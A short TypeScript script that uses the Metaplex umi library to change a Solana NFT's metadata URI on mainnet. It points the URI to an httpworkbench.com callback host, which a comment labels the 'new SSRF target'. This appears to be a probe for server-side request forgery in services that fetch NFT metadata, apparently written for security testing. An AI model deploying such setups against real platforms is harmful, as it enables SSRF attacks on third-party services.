import { createUmi } from "@metaplex-foundation/umi-bundle-defaults";
import {
  updateV1,
  mplTokenMetadata,
  fetchMetadataFromSeeds,
} from "@metaplex-foundation/mpl-token-metadata";
import {
  keypairIdentity,
  createSignerFromKeypair,
  publicKey,
} from "@metaplex-foundation/umi";
import { readFileSync } from "fs";

const MINT_ADDRESS = "6Ne1HzE6TdHUxGG67SFR26BU6dYa1LojMeXroxPSGTf1"; // your NFT mint
const NEW_URI = "https://534t7pe5.instances.httpworkbench.com/nft.json";         // new SSRF target
const RPC_URL = "https://api.mainnet-beta.solana.com";

const umi = createUmi(RPC_URL).use(mplTokenMetadata());

const rawKey = JSON.parse(readFileSync("./wallet.json", "utf-8"));
const umiKeypair = umi.eddsa.createKeypairFromSecretKey(new Uint8Array(rawKey));
const signer = createSignerFromKeypair(umi, umiKeypair);
umi.use(keypairIdentity(signer));

const mint = publicKey(MINT_ADDRESS);

// fetch current on-chain metadata
const metadata = await fetchMetadataFromSeeds(umi, { mint });

const { signature } = await updateV1(umi, {
  mint,
  authority: signer,
  data: {
    ...metadata,
    uri: NEW_URI,   // ← only changing this
  },
}).sendAndConfirm(umi);

console.log("✅ NFT updated");
console.log("New URI:", NEW_URI);
console.log("Signature:", Buffer.from(signature).toString("base64"));
console.log(`Explorer: https://explorer.solana.com/address/${MINT_ADDRESS}`);
